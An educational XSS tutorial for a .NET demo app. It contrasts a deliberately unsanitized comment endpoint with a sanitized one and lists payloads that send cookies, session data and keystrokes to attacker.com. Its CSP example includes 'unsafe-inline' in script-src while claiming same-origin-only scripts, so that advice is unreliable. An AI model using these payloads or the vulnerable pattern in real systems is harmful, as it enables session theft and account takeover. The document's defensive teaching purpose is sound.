# Cross-Site Scripting (XSS) Attack Examples and Prevention

⚠️ **EDUCATIONAL PURPOSE ONLY** - These examples are for defensive, educational, and testing use only. Don't use them against systems you don't own or have permission to test.

## Overview

This project demonstrates both vulnerable and secure implementations for handling user input that could contain malicious JavaScript code. Cross-Site Scripting (XSS) occurs when applications include untrusted data in web pages without proper validation or escaping, allowing attackers to execute scripts in victims' browsers.

## 🚨 XSS Attack Types

### 1. Stored XSS (Persistent)
- Malicious script is stored in the database
- Executed whenever the stored data is displayed
- **Most dangerous** because it affects all users who view the content

### 2. Reflected XSS (Non-Persistent)
- Malicious script is reflected off the web server
- Usually delivered via URL parameters or form data
- Affects users who click malicious links

### 3. DOM-Based XSS
- Vulnerability exists in client-side code
- JavaScript modifies the DOM with untrusted data
- Server never sees the malicious payload

## 🚨 Vulnerable XSS Implementation (`/api/XssDemo`)

The `XssDemoController` demonstrates both vulnerable and secure approaches:

### Vulnerable Endpoint (`/api/XssDemo/vulnerable`)

```csharp
// DANGEROUS - NEVER DO THIS!
[HttpPost("vulnerable")]
public async Task<IActionResult> PostVulnerable([FromBody] CreateUpdateCommentDto input)
{
    // Saves raw text including any <script> etc.
    await _commentRepository.AddAsync(new Comment(input.AuthorId, input.Text));
    return Ok();
}
```

**What makes this vulnerable:**
- Stores user input **without any sanitization**
- Allows HTML tags and JavaScript to be saved directly
- When displayed in a web page, scripts will execute

### Attack Payloads for Testing

#### 1. Basic Script Injection
```javascript
<script>alert('XSS Attack!');</script>
```

#### 2. Cookie Theft
```javascript
<script>
document.location='http://attacker.com/steal.php?cookie='+document.cookie;
</script>
```

#### 3. Session Hijacking
```javascript
<script>
fetch('http://attacker.com/steal', {
    method: 'POST',
    body: JSON.stringify({
        sessionId: document.cookie,
        url: window.location.href,
        userAgent: navigator.userAgent
    })
});
</script>
```

#### 4. Keylogger
```javascript
<script>
document.addEventListener('keypress', function(e) {
    fetch('http://attacker.com/keylog', {
        method: 'POST',
        body: 'key=' + e.key + '&page=' + window.location.href
    });
});
</script>
```

#### 5. Hidden Form Submission
```javascript
<script>
var form = document.createElement('form');
form.method = 'POST';
form.action = '/api/user/delete';
form.style.display = 'none';
document.body.appendChild(form);
form.submit();
</script>
```

#### 6. HTML Injection without Script Tags
```html
<img src="x" onerror="alert('XSS via onerror')">
<body onload="alert('XSS via onload')">
<iframe src="javascript:alert('XSS via iframe')"></iframe>
<svg onload="alert('XSS via SVG')"></svg>
```

#### 7. Event Handler Injection
```html
<div onclick="alert('XSS via onclick')" style="width:100px;height:100px;background:red;">Click me</div>
<input type="text" onfocus="alert('XSS via onfocus')" value="Focus me">
<a href="javascript:alert('XSS via href')">Click this link</a>
```

### Testing the Vulnerable Endpoint

**Request:**
```bash
curl -X POST "https://localhost:5001/api/XssDemo/vulnerable" \
  -H "Content-Type: application/json" \
  -d '{
    "authorId": "test-user",
    "text": "<script>alert('"'"'Stored XSS Attack!'"'"');</script>"
  }'
```

**Result:** The malicious script is stored in the database and will execute when displayed.

## 🛡️ Safe XSS Implementation (`/api/XssDemo/safe`)

The safe endpoint demonstrates proper input sanitization:

```csharp
[HttpPost("safe")]
public async Task<IActionResult> PostSafe([FromBody] CreateUpdateCommentDto input)
{
    _sanitizer.AllowedTags.Clear();
    _sanitizer.AllowedAttributes.Clear();

    var cleaned = _sanitizer.Sanitize(input.Text);

    await _commentRepository.AddAsync(new Comment(input.AuthorId, cleaned));
    return Ok();
}
```

**How it works:**
1. **Clears all allowed tags** - No HTML tags are permitted
2. **Clears all allowed attributes** - No HTML attributes are permitted  
3. **Sanitizes input** - Uses HtmlSanitizer to remove dangerous content
4. **Stores cleaned text** - Only safe text is saved to database

### HtmlSanitizer Configuration

```csharp
private readonly HtmlSanitizer _sanitizer;

public XssDemoController(ICommentRepository commentRepository)
{
    _commentRepository = commentRepository;
    _sanitizer = new HtmlSanitizer(); // default removes scripts, event handlers, dangerous attributes
    
    // Optionally allow a small set of safe tags:
    // _sanitizer.AllowedTags.Add("b"); 
    // _sanitizer.AllowedTags.Add("i");
    // _sanitizer.AllowedTags.Add("em");
    // _sanitizer.AllowedTags.Add("strong");
}
```

### Testing the Safe Endpoint

**Request:**
```bash
curl -X POST "https://localhost:5001/api/XssDemo/safe" \
  -H "Content-Type: application/json" \
  -d '{
    "authorId": "test-user",
    "text": "<script>alert('"'"'This will be removed!'"'"');</script>Hello <b>World</b>"
  }'
```

**Result:** Script tags are removed, only safe text "Hello World" is stored.

## 🛡️ XSS Prevention Strategies

### 1. Input Sanitization (Server-Side)

#### Using HtmlSanitizer (.NET)
```csharp
// Install: HtmlSanitizer NuGet package
var sanitizer = new HtmlSanitizer();

// Complete sanitization (remove all HTML)
sanitizer.AllowedTags.Clear();
sanitizer.AllowedAttributes.Clear();
var cleaned = sanitizer.Sanitize(userInput);

// Allow specific safe tags
sanitizer.AllowedTags.AddRange(new[] { "b", "i", "em", "strong", "p" });
sanitizer.AllowedAttributes.Clear(); // Still remove all attributes
var partiallyClean = sanitizer.Sanitize(userInput);
```

#### Manual HTML Encoding
```csharp
// Basic HTML encoding
var encoded = System.Net.WebUtility.HtmlEncode(userInput);
// Converts: <script> → &lt;script&gt;

// For attributes
var attributeEncoded = System.Net.WebUtility.HtmlAttributeEncode(userInput);
```

### 2. Output Encoding (Client-Side)

#### JavaScript
```javascript
// Encode before inserting into DOM
function htmlEncode(str) {
    const div = document.createElement('div');
    div.textContent = str;
    return div.innerHTML;
}

// Safe DOM manipulation
element.textContent = userInput; // Safe - treats as text
element.innerHTML = htmlEncode(userInput); // Safe - encoded first

// NEVER do this with user input:
element.innerHTML = userInput; // DANGEROUS!
```

#### React.js (Automatic Escaping)
```jsx
// React automatically escapes JSX expressions
function Comment({ text }) {
    return <div>{text}</div>; // Safe - automatically escaped
}

// Dangerous - bypasses React's protection
function UnsafeComment({ text }) {
    return <div dangerouslySetInnerHTML={{__html: text}} />; // DANGEROUS!
}
```

### 3. Content Security Policy (CSP)

Add CSP headers to prevent XSS execution:

```csharp
// In Program.cs
app.Use(async (context, next) =>
{
    context.Response.Headers.Add("Content-Security-Policy", 
        "default-src 'self'; " +
        "script-src 'self' 'unsafe-inline'; " +
        "style-src 'self' 'unsafe-inline'; " +
        "img-src 'self' data: https:; " +
        "font-src 'self' https:; " +
        "connect-src 'self'; " +
        "frame-ancestors 'none';"
    );
    await next();
});
```

**CSP Directives:**
- `default-src 'self'` - Only load resources from same origin
- `script-src 'self'` - Only execute scripts from same origin
- `style-src 'self'` - Only load stylesheets from same origin
- `img-src 'self' data: https:` - Allow images from same origin, data URLs, and HTTPS
- `frame-ancestors 'none'` - Prevent embedding in frames (clickjacking protection)

### 4. Input Validation

```csharp
// Validate input before processing
public class CreateUpdateCommentDto
{
    [Required]
    [StringLength(1000, MinimumLength = 1)]
    [RegularExpression(@"^[^<>]*$", ErrorMessage = "HTML tags are not allowed")]
    public string Text { get; set; }
    
    [Required]
    [StringLength(50)]
    public string AuthorId { get; set; }
}
```

### 5. HttpOnly Cookies

```csharp
// In Program.cs - Configure authentication cookies
builder.Services.ConfigureApplicationCookie(options =>
{
    options.Cookie.HttpOnly = true; // Prevents JavaScript access to cookies
    options.Cookie.Secure = true;   // Only send over HTTPS
    options.Cookie.SameSite = SameSiteMode.Strict; // CSRF protection
});
```

## 🧪 Testing Your XSS Defenses

### Automated Testing

#### Create Test Cases

```csharp
[Test]
public async Task PostSafe_ShouldRemoveScriptTags()
{
    // Arrange
    var maliciousInput = new CreateUpdateCommentDto(
        "test-user", 
        "<script>alert('xss');</script>Hello World"
    );
    
    // Act
    var result = await _controller.PostSafe(maliciousInput);
    
    // Assert
    var comments = await _commentRepository.GetAllAsync();
    var savedComment = comments.Last();
    
    Assert.That(savedComment.Text, Does.Not.Contain("<script>"));
    Assert.That(savedComment.Text, Does.Contain("Hello World"));
}

[Test]
public async Task PostSafe_ShouldRemoveEventHandlers()
{
    // Arrange
    var maliciousInput = new CreateUpdateCommentDto(
        "test-user", 
        "<img src='x' onerror='alert(1)'>Valid content"
    );
    
    // Act
    var result = await _controller.PostSafe(maliciousInput);
    
    // Assert
    var comments = await _commentRepository.GetAllAsync();
    var savedComment = comments.Last();
    
    Assert.That(savedComment.Text, Does.Not.Contain("onerror"));
    Assert.That(savedComment.Text, Does.Not.Contain("alert"));
}
```

### Manual Testing Payloads

#### 1. Script Tag Variations
```html
<script>alert('Basic XSS')</script>
<SCRIPT>alert('Uppercase')</SCRIPT>
<script src="http://evil.com/xss.js"></script>
<script>eval('alert(1)')</script>
```

#### 2. Event Handler Injection
```html
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<iframe src=javascript:alert(1)>
<input onfocus=alert(1) autofocus>
<select onfocus=alert(1) autofocus><option>test</select>
```

#### 3. JavaScript Pseudo-Protocol
```html
<a href="javascript:alert(1)">Click me</a>
<iframe src="javascript:alert(1)"></iframe>
<form action="javascript:alert(1)"><input type=submit>
```

#### 4. HTML5 Features
```html
<details open ontoggle=alert(1)>
<audio src=x onerror=alert(1)>
<video src=x onerror=alert(1)>
<source src=x onerror=alert(1)>
```

#### 5. CSS-based Attacks
```html
<style>@import'javascript:alert(1)'</style>
<div style="background-image:url(javascript:alert(1))">
<link rel=stylesheet href="javascript:alert(1)">
```

## 🛡️ XSS Prevention Checklist

### ✅ Server-Side Defenses

- [ ] **Input Sanitization** - Use HtmlSanitizer or similar library
- [ ] **Output Encoding** - Encode data when displaying in HTML
- [ ] **Input Validation** - Reject input with suspicious patterns
- [ ] **Content Security Policy** - Implement strict CSP headers
- [ ] **HttpOnly Cookies** - Prevent JavaScript access to session cookies

### ✅ Client-Side Defenses

- [ ] **Framework Protection** - Use React, Angular, Vue.js automatic escaping
- [ ] **Safe DOM APIs** - Use `textContent` instead of `innerHTML`
- [ ] **Validate URLs** - Check `href` and `src` attributes before use
- [ ] **Escape User Data** - Always encode before inserting into DOM

### ✅ Additional Security Measures

- [ ] **Regular Security Audits** - Test for XSS vulnerabilities regularly
- [ ] **Developer Training** - Educate team on secure coding practices
- [ ] **Automated Scanning** - Use tools like OWASP ZAP, Burp Suite
- [ ] **Security Headers** - Implement X-Frame-Options, X-Content-Type-Options

### ✅ Code Review Checklist

- [ ] No direct assignment to `innerHTML` with user data
- [ ] All user input is sanitized before storage
- [ ] Output encoding is applied when displaying user data
- [ ] CSP headers are properly configured
- [ ] Event handlers don't execute user-controlled JavaScript
- [ ] URL validation for `href` and `src` attributes

## 🔧 Implementation Examples

### Complete Safe Comment System

```csharp
[ApiController]
[Route("api/[controller]")]
public class CommentsController : ControllerBase
{
    private readonly ICommentRepository _commentRepository;
    private readonly HtmlSanitizer _sanitizer;

    public CommentsController(ICommentRepository commentRepository)
    {
        _commentRepository = commentRepository;
        _sanitizer = new HtmlSanitizer();
        
        // Configure allowed tags for rich text (optional)
        _sanitizer.AllowedTags.Clear(); // Start with no tags allowed
        _sanitizer.AllowedTags.AddRange(new[] { "b", "i", "em", "strong", "p", "br" });
        
        // Remove all attributes to prevent event handlers
        _sanitizer.AllowedAttributes.Clear();
        
        // Explicitly allow safe attributes if needed
        _sanitizer.AllowedAttributes.Add("class");
        _sanitizer.AllowedAttributes.Add("id");
    }

    [HttpPost]
    public async Task<IActionResult> CreateComment([FromBody] CreateCommentDto dto)
    {
        // 1. Validate input
        if (!ModelState.IsValid)
            return BadRequest(ModelState);

        // 2. Additional length check
        if (dto.Text.Length > 1000)
            return BadRequest("Comment too long");

        // 3. Sanitize HTML
        var sanitizedText = _sanitizer.Sanitize(dto.Text);

        // 4. Additional validation after sanitization
        if (string.IsNullOrWhiteSpace(sanitizedText))
            return BadRequest("Comment cannot be empty after sanitization");

        // 5. Save to database
        var comment = new Comment(dto.AuthorId, sanitizedText);
        await _commentRepository.AddAsync(comment);

        return Ok(new { Id = comment.Id, Text = sanitizedText });
    }

    [HttpGet]
    public async Task<IActionResult> GetComments()
    {
        var comments = await _commentRepository.GetAllAsync();
        
        // Even when returning data, ensure it's properly encoded
        var safeComments = comments.Select(c => new
        {
            c.Id,
            c.AuthorId,
            Text = WebUtility.HtmlEncode(c.Text), // Additional encoding for paranoia
            c.CreatedAt
        });

        return Ok(safeComments);
    }
}
```

### Frontend Integration (React Example)

```jsx
// Safe React component for displaying comments
function CommentList({ comments }) {
    return (
        <div>
            {comments.map(comment => (
                <div key={comment.id} className="comment">
                    <strong>{comment.authorId}</strong>: 
                    {/* React automatically escapes this content */}
                    <span>{comment.text}</span>
                </div>
            ))}
        </div>
    );
}

// Safe way to allow some HTML (if needed)
import DOMPurify from 'dompurify';

function SafeHTMLComment({ htmlContent }) {
    const sanitizedHTML = DOMPurify.sanitize(htmlContent, {
        ALLOWED_TAGS: ['b', 'i', 'em', 'strong', 'p', 'br'],
        ALLOWED_ATTR: []
    });

    return (
        <div 
            dangerouslySetInnerHTML={{__html: sanitizedHTML}}
        />
    );
}
```

## 📚 Additional Resources

- [OWASP XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [Content Security Policy (CSP) Guide](https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP)
- [HtmlSanitizer Documentation](https://github.com/mganss/HtmlSanitizer)
- [OWASP ZAP Security Testing](https://www.zaproxy.org/)
- [DOMPurify for Client-Side Sanitization](https://github.com/cure53/DOMPurify)

## ⚠️ Legal Disclaimer

These examples are provided for educational and defensive testing purposes only. Only use these techniques on systems you own or have explicit permission to test. Unauthorized testing of web applications is illegal and unethical.

Always ensure you have proper authorization before conducting any security testing.

---

**Remember**: The best defense against XSS is a **layered approach** combining input sanitization, output encoding, Content Security Policy, and secure coding practices throughout your application.